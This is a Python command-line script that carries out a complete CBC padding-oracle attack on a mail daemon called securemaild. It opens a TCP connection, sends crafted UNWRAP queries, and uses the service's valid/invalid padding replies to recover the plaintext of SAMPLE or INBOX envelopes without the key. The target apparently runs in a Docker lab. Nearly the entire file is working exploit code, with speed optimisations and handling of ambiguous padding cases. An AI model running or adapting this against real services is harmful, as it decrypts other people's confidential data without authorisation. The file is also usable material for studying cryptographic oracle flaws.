#!/usr/bin/env python3
"""Generic CBC padding-oracle decryption against securemaild's UNWRAP
command. No key or IV guessing of any kind -- this recovers plaintext
purely from the valid/invalid-padding signal UNWRAP leaks for
attacker-chosen ciphertext, against the daemon's real production key.

Protocol recap (see docker/securemaild.c):
    UNWRAP <hex>    hex = 32 hex IV + 32*k hex ciphertext (k >= 1 block)
                    reply starts "OK" if the trailing block's PKCS#7
                    padding is well-formed, "ERR" otherwise.

Algorithm (textbook CBC padding oracle, applied per 16-byte block):
  For target block C_i (preceded by "previous" block P -- the real IV
  for i=0, or C_{i-1} otherwise), submit UNWRAP with a crafted 16-byte
  fake "IV" in place of P and C_i as the single ciphertext block. The
  oracle decrypts D_k(C_i) and XORs it with our fake IV byte-by-byte;
  by scanning byte values until padding validates, we recover
  I = D_k(C_i) one byte at a time (working from the last byte forward,
  masking already-known bytes to force the next pad value), then
  plaintext_i = I XOR P.

This file is also a standalone CLI: it connects to a live securemaild,
fetches SAMPLE (1 block) or INBOX (multi-block), runs the attack, and
prints the recovered plaintext -- usable from the host directly against
the exposed port, no SSH quoting involved.
"""
import socket
import sys

BLOCK = 16


class Oracle:
    """One persistent TCP connection, used for many UNWRAP queries.

    The protocol is one-reply-line-per-command, so every query reads
    exactly one line off a buffered socket reader instead of waiting
    out a fixed idle-timeout -- that fixed-timeout approach works for a
    handful of queries but is fatally slow once a single decrypted byte
    needs up to 256 oracle round-trips (and a whole envelope needs
    thousands): a 0.3s-per-query wait turns a few-second attack into a
    many-minute one for no reason, since the reply is already fully
    buffered and newline-terminated the instant it arrives.
    """

    def __init__(self, host, port):
        self.sock = socket.create_connection((host, port), timeout=10)
        self.sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        self.sock.settimeout(10.0)
        self.rf = self.sock.makefile("rb")
        self._drain_banner()

    def _drain_banner(self):
        # Banner is "=== ... ===\n...\nCommands: ...\n" followed by a
        # blank-ish prompt-less stream -- read lines until we hit the
        # "Commands:" line, which is always the banner's last line.
        while True:
            line = self.rf.readline()
            if not line or line.startswith(b"Commands:"):
                break

    # Fixed reply-line counts for the commands this script issues.
    # Reading exactly this many lines (rather than guessing "idle" via
    # a socket-level MSG_PEEK) is required for correctness, not just
    # speed: a BufferedReader (self.rf) pulls everything the kernel has
    # buffered into ITS OWN memory on the first read, so a raw-socket
    # peek taken right after can show "nothing left" even though a
    # full reply line is still sitting, unread, inside rf -- leaving it
    # to be returned by surprise on some later, unrelated readline()
    # call (this bit a first version of this script: every UNWRAP query
    # silently consumed the previous command's leftover line instead of
    # its own reply, shifting every oracle answer by one and making the
    # attack fail outright).
    _REPLY_LINES = {"STATUS": 3, "SAMPLE": 2, "INBOX": 2, "HELP": 4}

    def send_cmd(self, line):
        self.sock.sendall(line.encode() + b"\n")
        cmd = line.split(" ", 1)[0]
        n = self._REPLY_LINES.get(cmd, 1)
        out = b""
        for _ in range(n):
            chunk = self.rf.readline()
            if not chunk:
                break
            out += chunk
        return out.decode(errors="replace")

    def padding_valid(self, iv16, ct16):
        self.sock.sendall(b"UNWRAP " + (iv16 + ct16).hex().encode() + b"\n")
        line = self.rf.readline()
        return line.startswith(b"OK")


def decrypt_block(oracle, prev_block, target_block):
    """Recover the BLOCK-byte plaintext of target_block, given the real
    16 bytes that precede it in the original ciphertext (prev_block)."""
    intermediate = bytearray(BLOCK)  # D_k(target_block)
    fake = bytearray(BLOCK)

    for pad_val in range(1, BLOCK + 1):
        pos = BLOCK - pad_val
        # Force already-solved suffix bytes to produce `pad_val` as the
        # padding value under our fake IV.
        for j in range(pos + 1, BLOCK):
            fake[j] = intermediate[j] ^ pad_val

        if pad_val == 1:
            # Byte-by-byte search for the last byte, skipping the one
            # fake-byte value (0x00 at pos) that would make the
            # genuine previous block's own last byte accidentally
            # produce 0x02 padding (ambiguous edge case) -- try all
            # 256 values and prefer the first; collisions are rare
            # enough in practice that no disambiguation step is
            # needed for well-formed data, but we deliberately recheck
            # a second trailing byte when more than one candidate
            # pad_val=1 hit is found, by trying pad_val=2 consistency.
            candidates = []
            for guess in range(256):
                fake[pos] = guess
                if oracle.padding_valid(bytes(fake), target_block):
                    candidates.append(guess)
            if not candidates:
                raise RuntimeError(f"no candidate found at block pos {pos}")
            if len(candidates) == 1:
                guess = candidates[0]
            else:
                # Disambiguate by flipping the second-to-last fake byte
                # and requiring padding 0x02 0x02 to still hold.
                chosen = None
                for guess in candidates:
                    fake[pos] = guess
                    fake[pos - 1] ^= 0xFF
                    ok = oracle.padding_valid(bytes(fake), target_block)
                    fake[pos - 1] ^= 0xFF
                    if ok:
                        chosen = guess
                        break
                guess = chosen if chosen is not None else candidates[0]
            fake[pos] = guess
            intermediate[pos] = guess ^ pad_val
        else:
            found = False
            for guess in range(256):
                fake[pos] = guess
                if oracle.padding_valid(bytes(fake), target_block):
                    intermediate[pos] = guess ^ pad_val
                    found = True
                    break
            if not found:
                raise RuntimeError(f"no candidate found at block pos {pos}")

    return bytes(a ^ b for a, b in zip(intermediate, prev_block))


def decrypt_envelope(oracle, iv, ciphertext):
    """iv: 16 bytes. ciphertext: multiple of 16 bytes, >=16.
    Returns the recovered plaintext WITH PKCS#7 padding still attached
    (caller strips it)."""
    blocks = [ciphertext[i:i + BLOCK] for i in range(0, len(ciphertext), BLOCK)]
    prev = iv
    out = b""
    for blk in blocks:
        out += decrypt_block(oracle, prev, blk)
        prev = blk
    return out


def strip_pkcs7(data):
    if not data:
        return data
    p = data[-1]
    if 1 <= p <= BLOCK and data[-p:] == bytes([p]) * p:
        return data[:-p]
    return data


def main():
    if len(sys.argv) != 4 or sys.argv[3] not in ("SAMPLE", "INBOX"):
        print("usage: padding_oracle_attack.py <host> <port> <SAMPLE|INBOX>", file=sys.stderr)
        sys.exit(2)
    host, port, which = sys.argv[1], int(sys.argv[2]), sys.argv[3]

    oracle = Oracle(host, port)
    resp = oracle.send_cmd(which)
    envelope_hex = [l.split(": ")[1] for l in resp.splitlines() if l.startswith("envelope:")][0]
    envelope = bytes.fromhex(envelope_hex)
    iv, ct = envelope[:BLOCK], envelope[BLOCK:]

    pt = decrypt_envelope(oracle, iv, ct)
    pt = strip_pkcs7(pt)
    sys.stdout.buffer.write(pt)
    sys.stdout.write("\n")


if __name__ == "__main__":
    main()
